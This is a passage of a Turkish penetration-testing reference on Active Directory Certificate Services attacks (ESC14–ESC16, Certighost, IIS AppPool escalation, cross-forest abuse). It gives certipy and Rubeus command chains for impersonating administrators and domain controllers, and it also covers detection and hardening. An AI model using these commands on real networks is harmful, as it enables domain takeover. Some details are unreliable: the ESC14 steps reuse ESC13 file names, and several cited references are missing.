- Bir saldırganın yasal olarak edinebileceği veya sahte olarak oluşturabileceği bir sertifikada karşılayabileceği başka tahmin edilebilir kalıplar ya da kriptografik olmayan tanımlayıcılar kullanmak (saldırgan bir CA'yı ele geçirmişse veya ESC1'deki gibi güvenlik açığı bulunan bir şablon bulmuşsa).

`altSecurityIdentities` özniteliği, aşağıdakiler gibi çeşitli eşleme biçimlerini destekler:

- `X509:<I>IssuerDN<S>SubjectDN` (tam Issuer ve Subject DN değerlerine göre eşler)
- `X509:<SKI>SubjectKeyIdentifier` (sertifikanın Subject Key Identifier uzantısı değerine göre eşler)
- `X509:<SR>SerialNumberBackedByIssuerDN` (Issuer DN tarafından örtük olarak nitelenen seri numarasına göre eşler) - bu standart bir biçim değildir; genellikle `<I>IssuerDN<SR>SerialNumber` kullanılır.
- `X509:<RFC822>EmailAddress` (SAN'daki RFC822 adına, genellikle e-posta adresine göre eşler)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (sertifikanın ham ortak anahtarının SHA1 karmasına göre eşler - genellikle güvenlidir)

Bu eşlemelerin güvenliği, eşlemedeki tanımlayıcılara bağlıdır. Microsoft, `X509:<RFC822>` dahil olmak üzere e-posta veya konu adlarına dayalı eşlemeleri **zayıf** olarak sınıflandırır. Tam Zorlama modunda, güçlü eşlemesi olmayan bir sertifika reddedilir; Eylül 2025 Windows güvenlik güncelleştirmesi, Uyumluluk moduna dönme seçeneğini kaldırdı. Bu nedenle, tek başına zayıf bir eşleme, günümüzde güvenilir bir kimliğe bürünme yöntemi değildir. Zayıf eşleme senaryosunu değerlendirmeden önce etki alanı denetleyicisinin gerçek yama düzeyini ve sertifika eşleme davranışını kontrol edin. `altSecurityIdentities` üzerinde yazma erişimi ayrı bir ipucudur: uygun bir güvenilir sertifikaya sahip bir saldırgan, geçerli izinlere ve sertifika doğrulamasına bağlı olarak **güçlü** ve açık bir eşleme ekleyebilir. [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) ve [ESC14 araştırmasına](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/) bakın.

Sertifika kimlik doğrulama hatalarının da tanılanması gerekir: hedef hesabın devre dışı bırakılması veya parolanın süresinin dolması, sertifikanın kendisi hâlâ geçerli olsa bile oturum açmayı engelleyebilir.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Kötüye Kullanım Senaryosu

ESC14, Active Directory'deki (AD) **açık sertifika eşlemelerini** , özellikle de `altSecurityIdentities` özniteliğini hedef alır. Bu öznitelik ayarlanmışsa (tasarım gereği veya yanlış yapılandırma nedeniyle), saldırganlar eşlemeyle eşleşen sertifikaları sunarak hesapların kimliğine bürünebilir.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Senaryo A: Saldırgan `altSecurityIdentities` Özniteliğine Yazabilir

 **Ön koşul**: Saldırganın hedef hesabın `altSecurityIdentities` özniteliğine yazma izni veya hedef AD nesnesinde aşağıdaki izinlerden biriyle bu izni verme yetkisi vardır:  
- `altSecurityIdentities` özelliğine yazma  
- `Public-Information` özelliğine yazma  
- Özelliğe yazma (tümü)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Sahip*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Senaryo B: Hedefte X509RFC822 (E-posta) Üzerinden Zayıf Eşleme Var

- **Tarihsel/koşullu ön koşul**: Hedefte `altSecurityIdentities` içinde zayıf bir X509RFC822 eşlemesi vardır, saldırgan bir kayıt sahibinin `mail` özniteliğini düzenleyebilir, ve uygun bir şablon, çakışan bir SID bağlaması olmaksızın söz konusu e-posta adresini istemci kimlik doğrulama sertifikasına dahil eder. Kimlik doğrulama için ayrıca zayıf eşlemeyi hâlâ kabul eden bir ortam gerekir; Tam Zorlama, yalnızca zayıf eşlemelere dayanan sertifika eşlemelerini reddeder. Tek başına yazılabilir bir `mail` özniteliği yalnızca bir ipucudur.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Senaryo C: Hedefte X509IssuerSubject Eşlemesi Var

- **Ön koşul**: Hedefte `altSecurityIdentities` içinde zayıf bir X509IssuerSubject açık eşlemesi vardır. Saldırgan, kurbanın sorumlu varlığındaki `cn` veya `dNSHostName` özniteliğini, hedefin X509IssuerSubject eşlemesinin konusuyla eşleşecek şekilde ayarlayabilir. Ardından saldırgan, kurban adına sertifika kaydedip bu sertifikayı kullanarak hedefin kimliğiyle kimlik doğrulaması yapabilir.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Senaryo D: Hedefte Yalnızca X509Subject Eşlemesi Var

- **Ön koşul**: Hedefin `altSecurityIdentities` içinde zayıf bir X509SubjectOnly açık eşlemesi vardır. Saldırgan, kurban asılının `cn` veya `dNSHostName` özniteliğini hedefin X509SubjectOnly eşlemesinin konusuyla eşleşecek şekilde ayarlayabilir. Ardından saldırgan, kurbanmış gibi bir sertifika alabilir ve bu sertifikayı hedef olarak kimlik doğrulamak için kullanabilir.
### <span class="translation-source-anchor" id="concrete-operations"></span>uygulamadaki somut adımlar
#### <span class="translation-source-anchor" id="scenario-a"></span>Senaryo A

`Machine` sertifika şablonundan sertifika isteyin

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Sertifikayı kaydedin ve dönüştürün

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Kimlik doğrulaması yapın (sertifikayı kullanarak)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Temizleme (isteğe bağlı)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Çeşitli saldırı senaryolarına yönelik daha ayrıntılı saldırı yöntemleri için şuraya bakın: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu Uygulama İlkeleri (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Açıklama

[ESC15 üzerine özgün araştırma](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc), V1 şablonu için yapılan bir istekte sağlanan uygulama ilkelerinin, yapılandırılmış Genişletilmiş Anahtar Kullanımını geçersiz kılabildiğini açıklar. **güncellenmemiş veren CA**.<sup>[[15]](#references)</sup> Bir adayın ayrıca, gerekli konu/istek özelliklerine izin veren ve engelleyici bir onay veya imza koşulu bulunmayan, yayımlanmış ve kayıt yapılabilen bir şablona ihtiyacı vardır. Yalnızca kayıt haklarının bulunması, istismarın mümkün olduğunu kanıtlamaz. Sertifika İstek Aracısı kullanımı ayrıca uygun bir ikinci şablona ve kayıt aracısı kısıtlamalarına bağlı olabilir; bu yolu öne sürmeden önce CA yama durumunu ve sertifikanın verilip verilmediğini doğrulayın.

### <span class="translation-source-anchor" id="abuse-7"></span>Kötüye Kullanım

[Certipy ayrıcalık yükseltme belgelerinde](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) daha ayrıntılı kullanım örnekleri bulunur.<sup>[[14]](#references)</sup>


CA'ya yama uygulanmamışsa, Certipy'nin `find` komutu ESC15'e karşı savunmasız olma ihtimali bulunan V1 şablonlarını belirlemeye yardımcı olabilir.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Senaryo A: Schannel üzerinden doğrudan kimliğe bürünme

**1. Adım: "Client Authentication" Uygulama İlkesini ve hedef UPN'sini ekleyerek bir sertifika isteyin.** Saldırgan `attacker@corp.local`, kayıt sahibinin konu bilgisini sağlamasına izin veren "WebServer" V1 şablonunu kullanarak `administrator@corp.local` hesabını hedef alır.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: "Enrollee supplies subject" seçeneğinin etkin olduğu savunmasız V1 şablonu.
- `-application-policies 'Client Authentication'`: CSR'nin Uygulama İlkeleri uzantısına `1.3.6.1.5.5.7.3.2` OID'sini ekler.
- `-upn 'administrator@corp.local'`: Kimliğe bürünmek için SAN içindeki UPN'yi ayarlar.

**2. Adım: Edinilen sertifikayı kullanarak Schannel (LDAPS) üzerinden kimlik doğrulayın.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Senaryo B: Kayıt Aracısı Suistimali Yoluyla PKINIT/Kerberos Kimliğine Bürünme

**1. Adım: V1 şablonundan ("Enrollee supplies subject" etkin) "Certificate Request Agent" Uygulama İlkesi ekleyerek bir sertifika isteyin.** Bu sertifika, saldırganın (`attacker@corp.local`) kayıt aracısı olmasını sağlar. Burada saldırganın kendi kimliği için UPN belirtilmez; amaç aracı yeteneği elde etmektir.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: OID `1.3.6.1.4.1.311.20.2.1` değerini ekler.

**2. Adım: Ayrıcalıklı bir hedef kullanıcı adına sertifika istemek için "aracı" sertifikasını kullanın.** Bu, 1. Adımda alınan sertifikanın aracı sertifikası olarak kullanıldığı ESC3 benzeri bir adımdır.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**3. Adım: "On-behalf-of" sertifikasını kullanarak ayrıcalıklı kullanıcı olarak kimlik doğrulaması yapın.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>CA'de Güvenlik Uzantısı Devre Dışı (Genel)-ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Açıklama

**ESC16 (szOID_NTDS_CA_SECURITY_EXT Uzantısının Eksikliği Yoluyla Ayrıcalık Yükseltme)** , CA genelinde **szOID_NTDS_CA_SECURITY_EXT** SID uzantısının bastırılmasını ifade eder. Bu bir yapılandırma göstergesidir; bir sertifikanın başka bir hesap olarak kimlik doğrulaması yapabileceğinin kanıtı değildir. Kimliğe bürünmek için ayrıca ilgili hesap özniteliklerinin veya eşlemenin denetlenmesi, kayda izin veren bir istemci kimlik doğrulama şablonu ve gerçek etki alanı denetleyicisi ya da hizmet tarafından kabul edilen bir sertifika eşleme yolu gerekir. Tam Zorlama modundaki yamalı bir KDC, başka bir güçlü eşlemesi olmayan SID uzantısız sertifikaları reddeder; aşağıdaki yalnızca UPN kullanan Kerberos yordamı, zayıf eşlemeyi hâlâ kabul eden eski veya uyumluluk modundaki KDC'ler için geçerlidir. Bkz. [Microsoft'un sertifika eşleme ve zorlama yönergeleri](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Ayrıntılı ilke hakkında daha fazla bilgi edinmek için bu makaleye de başvurabilirsiniz:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Kötüye Kullanım

Aşağıdaki tarihsel, yalnızca UPN kullanan Kerberos örneği [Certipy'nin ESC16 belgelerini](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally) temel alır. Bu, ortaya çıkan zayıf eşlemeyi hâlâ kabul eden bir KDC gerektirir; `StrongCertificateBindingEnforcement=1`, 9 Eylül 2025 Windows güvenlik güncelleştirmesinden sonra artık desteklenen bir geçersiz kılma seçeneği değildir.<sup>[[14]](#references)</sup>

Active Directory Certificate Services (AD CS) ortamının **ESC16** güvenlik açığına sahip olup olmadığını belirlemek için

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**1. Adım: Kurban hesabının ilk UPN değerini okuyun (isteğe bağlı - geri yükleme için).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**2. Adım: Kurban hesabının UPN değerini hedef yöneticinin `sAMAccountName` değerine güncelleyin.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**3. Adım: (Gerekirse) "Kurban" hesabının kimlik bilgilerini edinin (ör. Shadow Credentials aracılığıyla).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**4. Adım: ESC16 yapılandırılmış CA'de, hesabın kayıt olabildiği istemci kimlik doğrulama şablonundan (ör. "User") "kurban" kullanıcı olarak bir sertifika isteyin.** CA, düzenlenen sertifikadan SID güvenlik uzantısını çıkarır; ancak bu, tek başına kullanılabilir bir kimlik doğrulama eşlemesi sağlamaz. Kerberos kimlik bilgisi önbelleği ortam değişkenini ayarlayın (kabuk komutu):

```bash
export KRB5CCNAME=victim.ccache
```

Ardından sertifikayı isteyin:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Adım 5: "Kurban" hesabının UPN'sini geri alın.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Bu zayıf eşlemeyi kabul eden eski veya uyumluluk modundaki bir KDC'de hedef yönetici olarak kimlik doğrulaması yapın.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Sahte LDAP/LSA takip geri çağrısı kimlik ikamesi (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Açıklama

**Certighost** , CA'nın verilen sertifikaya yerleştirilmesi gereken kimliği belirlemek için istekte bulunanın sağladığı istek özniteliklerine güvendiği bir **AD CS kayıt takip / geri çağrı yolunu** kötüye kullanır. Herkese açık PoC'de oluşturulan istek şunları içerir:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: CA'nın bağlanacağı, saldırganın kontrolündeki ana bilgisayar/IP
- **`rmd`**: taklit edilecek **hedef Etki Alanı Denetleyicisinin DNS adı**

CA bu takibi gerçekleştirirse saldırgana **SMB/LSA (`445`)** ve **LDAP (`389`)** üzerinden bağlanır. Saldırgan, geri çağrı oturumunun geçerli bir etki alanı sorumlusu olarak kimlik doğrulaması yapması için **gerçek bir makine hesabı** kullanır (genellikle varsayılan **`ms-DS-MachineAccountQuota`** aracılığıyla oluşturulur); ancak sahte hizmetler bunun yerine **hedef DC'nin** kimlik özniteliklerini döndürür:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

CA, döndürülen kimliği kimliği doğrulanmış geri çağrı sorumlusuna **şifreleme yoluyla bağlamazsa**, oturum saldırganın kontrolündeki makine hesabıyla kimlik doğrulaması yapmış olsa bile **Etki Alanı Denetleyicisi** için sertifika verebilir. Bu hata, kavramsal olarak **Certifried**'den farklıdır: saldırgan, `dNSHostName` gibi AD özniteliklerini yeniden yazmak yerine **CA geri çağrı çözümlemesi sırasında kimlik verilerini ikame eder**.<sup>[[2]](#references)</sup>

**Gerekli ön koşullar:**

- Düşük ayrıcalıklı **etki alanı kimlik bilgileri**
- Bir **bilgisayar hesabı oluşturabilme veya mevcut bir hesabı yeniden kullanabilme**
- **CA'dan** saldırganın kontrolündeki **`389` ve `445` numaralı bağlantı noktalarına** ağ erişimi
- Güvenlik açığı bulunan / yamalanmamış CA istek yolu (**14 Temmuz 2026** tarihli Microsoft güncellemesi, **`cdc` için DC doğrulaması** ve **çözümlenen SID karşılaştırması** ekledi)

Ortaya çıkan **`.pfx`** daha sonra **PKINIT** için kullanılabilir; böylece bir **`.ccache`** ve yayımlanan PoC akışında **hedef DC'nin NT karması** elde edilir. Bu, normalde **etki alanının tamamen ele geçirilmesi** için yeterlidir.

### <span class="translation-source-anchor" id="abuse-9"></span>Kötüye Kullanım

Herkese açık PoC, tüm zinciri otomatikleştirir:<sup>[[1]](#references)</sup>

1. Saldırganın kontrolündeki bir **makine hesabı** oluşturun veya mevcut bir hesabı yeniden kullanın.
2. `389` ve `445` numaralı bağlantı noktalarında **sahte LDAP ve SMB/LSA dinleyicilerini** başlatın.
3. Saldırganın kontrolündeki **`cdc`** ve hedef **`rmd`** özniteliklerini içeren bir sertifika isteği gönderin.
4. CA'nın denetlediğiniz makine hesabı olarak sahte dinleyicilere kimlik doğrulaması yapmasını sağlayın; kimlik sorgularını yanıtlarken **hedef DC** özniteliklerini kullanın.
5. CA tarafından imzalanmış bir **DC sertifikası** alın ve ardından bunu **PKINIT** için kullanın.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

PoC'deki kullanışlı çalışma zamanı bayrakları:

- `--listener <ip>`: `cdc` içinde duyurulan geri çağrı IP'sini açıkça seçer
- `--computer-name <NAME$>`: yeni bir hesap oluşturmak yerine mevcut bir makine hesabını yeniden kullanır

**Operasyonel notlar:**

- PoC, **ayrıcalıklı bağlantı noktalarına** (`389` ve `445`) bağlandığı için **root** gerektirir.
- Başarılı istismar, yerel olarak bir **DC `.pfx`** ve bir **Kerberos `.ccache`** dosyası yazar.
- Sertifika bir **Etki Alanı Denetleyicisi hesabıyla** eşleştiğinden sonraki işlemler arasında **sertifika tabanlı Kerberos kimlik doğrulaması**, **DCSync** ve kurtarılan **makine NT karmasının** yeniden kullanılması bulunabilir.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>IIS AppPool makine kaydının aynı ana makinedeki Administrator hesabına yükseltilmesi

`ApplicationPoolIdentity` olarak çalışan bir IIS havuzu, ağ kaynaklarına giden bağlantılarda ana makinesinin **bilgisayar hesabını** kullanır. Bu nedenle, `IIS AppPool\<POOL>` olarak kod yürütme yerel belirteçte düşük ayrıcalıklı kalırken CA'nın istekte kimlik doğrulamasını `HOST$` olarak yaptığı bir AD CS isteği gönderebilir; bu, belirteç taklidi değil, dışarı giden bir kimlik geçişidir, Potato tarzı yerel ayrıcalık yükseltmesi de değildir.<sup>[[19]](#references)[[20]](#references)</sup>

Bu zincir; etki alanına katılmış bir IIS ana makinesi, RPC üzerinden erişilebilen bir Enterprise CA, bilgisayarın kayıt yetkisine sahip olduğu yayımlanmış bir makine kimlik doğrulama şablonu, PKINIT desteği ve KDC/SMB erişilebilirliği gerektirir. Özel bir havuz kimliği dış giden sorumluyu değiştirir; bu nedenle `ApplicationPoolIdentity` kullandığını doğrulamadan `HOST$` olduğunu varsaymayın.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Saldırganın kontrolündeki anahtarla kayıt

Anahtar çiftini ve CSR'yi IIS sunucusunun dışında oluşturun ve özel anahtarı saklayın. Ele geçirilmiş worker'dan **yalnızca CSR'yi** gönderin. [Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx), `CertificateAuthority.Request` örneğini oluşturur, `CertificateTemplate:Machine` değerini ayarlar, `ICertRequest::Submit` çağrısını yapar ve verilen sertifikayı döndürür. CA yapılandırma dizesi olarak `CAHOST\CA-NAME` kullanın; normal bir `Machine` şablonu konu adını AD'den oluşturur, dolayısıyla istekte bulunanın sağladığı konu/SAN verileri gerekmez.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Döndürülen sertifikayı **eşleşen ve saklanan anahtarla** birleştirin. `certutil -MergePFX machine_cert.cer machine_cert.pfx` yalnızca Windows sertifikayı erişilebilir bir özel anahtarla zaten ilişkilendirebiliyorsa çalışır; ayrı PEM dosyaları için PKCS#12'yi açıkça oluşturun:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

PKINIT için PFX'yi kullanın ve döndürülen bilgisayar TGT'sini hemen içeri aktarmak yerine base64 olarak saklayın:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self ve aynı ana makinedeki hizmetin ikamesi

S4U2Self, bir hizmetin başka bir kullanıcının yetkilendirme verilerini içeren **kendisine yönelik** bir bilet almasını sağlar. Bilgisayar TGT'siyle Rubeus, ayrıcalıklı bir kullanıcı için bu bileti isteyebilir, döndürülen KRB-CRED içindeki hizmet adını CIFS olarak değiştirebilir ve bileti enjekte edebilir. Bu, yerel “kendine devret” ilkelidir: S4U2Proxy veya `msDS-AllowedToDelegateTo` girdisi gerektirmez.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Değiştirilen bilet yalnızca **aynı bilgisayar hesabındaki/anahtarındaki** hizmetler tarafından kullanılabilir (burada, `HOST` üzerindeki CIFS). Diğer etki alanı bilgisayarlarında kullanılabilecek yeniden kullanılabilir bir Administrator bileti değildir. Ayrıca, gösterilen sonuç Administrator olarak ayrıcalıklı SMB/dosya sistemi erişimidir; yerel bir `NT AUTHORITY\SYSTEM` işlemi elde etmek için yine de ayrı bir uzaktan yürütme adımı gerekir.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Tespit ve güçlendirme

- CA'de, Certification Services olaylarından **4886** (istek alındı) ve **4887** (verildi) kayıtlarını ilişkilendirerek IIS sunucusu hesaplarının beklenmedik `Machine` şablonu isteklerini tespit edin.<sup>[[19]](#references)[[24]](#references)</sup>
- DC'lerde, sertifika ön kimlik doğrulaması kullanıldığında **4768** olayı sertifika alanlarını içerir; web sunucusu hesapları için olağandışı PKINIT TGT isteklerine karşı uyarı oluşturun. Ardından, ayrıcalıklı kimliğe bürünülmüş bir kimliği ve aynı ana bilgisayarı içeren **4769** isteklerini inceleyin. Rubeus `/altservice`, KRB-CRED hizmet adını istemci tarafında değiştirdiğinden, DC tarafındaki 4769 hizmet adının `cifs` olmasını şart koşmayın.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- `w3wp.exe`'nin CA RPC uç noktalarına erişmesini, beklenmedik ASPX dosyalarının oluşturulmasını, Kerberos kimlik doğrulamasıyla yönetim paylaşımlarına erişilmesini ve sırları dökme etkinliklerini araştırın. Mümkün olduğunda uygulama katmanının CA RPC/KDC/SMB erişimini kısıtlayın ve operasyonel açıdan gerekli olmayan bilgisayar kayıt haklarını veya makine kimlik doğrulama şablonlarını kaldırın.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Sertifikalarla Ormanların Ele Geçirilmesi Edilgen Çatıda Açıklandı

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Ele Geçirilmiş CA'lerle Orman Güven İlişkilerinin Kırılması

**Ormanlar arası kayıt** yapılandırması nispeten kolay hale getirilmiştir. Kaynak ormanın **kök CA sertifikası** , yöneticiler tarafından **hesap ormanlarında yayımlanır** ve kaynak ormandaki **kurumsal CA** sertifikaları, her hesap ormanındaki **`NTAuthCertificates` ve AIA kapsayıcılarına eklenir**. Açıklığa kavuşturmak gerekirse, bu düzenleme **kaynak ormandaki CA'ye, PKI'yi yönettiği diğer tüm ormanlar üzerinde tam denetim** verir. Bu CA'nin **saldırganlar tarafından ele geçirilmesi** durumunda, hem kaynak hem de hesap ormanlarındaki tüm kullanıcılar için sertifikalar **onlar tarafından sahte olarak oluşturulabilir** ve böylece ormanın güvenlik sınırı aşılmış olur.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Yabancı Asillere Verilen Kayıt Ayrıcalıkları

Çok ormanlı ortamlarda, **sertifika şablonları yayımlayan** ve **Kimliği Doğrulanmış Kullanıcılara veya yabancı asillere** (kurumsal CA'nin ait olduğu ormanın dışındaki kullanıcılar/gruplar) **kayıt ve düzenleme hakları** tanıyan Kurumsal CA'lerle ilgili dikkatli olunmalıdır.\
Bir güven ilişkisi üzerinden kimlik doğrulaması yapıldığında, AD kullanıcının belirtecine **Kimliği Doğrulanmış Kullanıcılar SID'sini** ekler. Dolayısıyla, bir etki alanında **Kimliği Doğrulanmış Kullanıcılara kayıt hakkı tanıyan** bir şablona sahip Kurumsal CA varsa, başka bir ormandaki bir kullanıcı potansiyel olarak bu şablona **kayıt olabilir**. Benzer şekilde, bir şablon tarafından **yabancı bir asile açıkça kayıt hakları veriliyorsa**, bu durum **ormanlar arası bir erişim denetimi ilişkisi** oluşturur ve bir ormandaki bir asilin başka bir ormandaki şablona **kaydolmasını** sağlar.

Her iki senaryo da bir ormandan diğerine **saldırı yüzeyinin genişlemesine** yol açar. Sertifika şablonunun ayarları, saldırganın yabancı bir etki alanında ek ayrıcalıklar elde etmesi için istismar edilebilir.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [aniqfakhrul/CVE-2026-54121 PoC deposu](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Certighost teknik analizi](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – SpecterOps Blogu](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Sertifikalı ve Sahibi Belirli: Active Directory Sertifika Hizmetlerinin Kötüye Kullanılması](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, BloodHound GUI, Yeni Kimlik Doğrulama ve İstek Yöntemleri ve Daha Fazlası](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Gölge Kimlik Bilgileri: Hesap Ele Geçirmek için Anahtar Güveni Hesap Eşlemesinin Kötüye Kullanılması](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Gelişmiş Anahtarın (Yanlış) Kullanımının Öyküsü](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – RPC üzerinden AD Sertifika Hizmetlerine Aktarma](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: YubiHSM ile ADCS CA'ya kabuk erişimi](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – ADCS ESC13 Kötüye Kullanım Tekniği](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – ADCS ESC14 Kötüye Kullanım Tekniği](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Certipy Wiki – Ayrıcalık Yükseltme (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: Sıradan Bir AD CS ESC'sinden Daha Fazlası](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: Hatalı Yapılandırma ve İstismar](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – “Kendine Yetki Devret” Konusunu Yeniden Ele Almak](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – IIS AD CS kayıt PoC'si](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – AD CS RPC Uç Noktası aracılığıyla IIS AppPool'dan Ayrıcalık Yükseltme](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
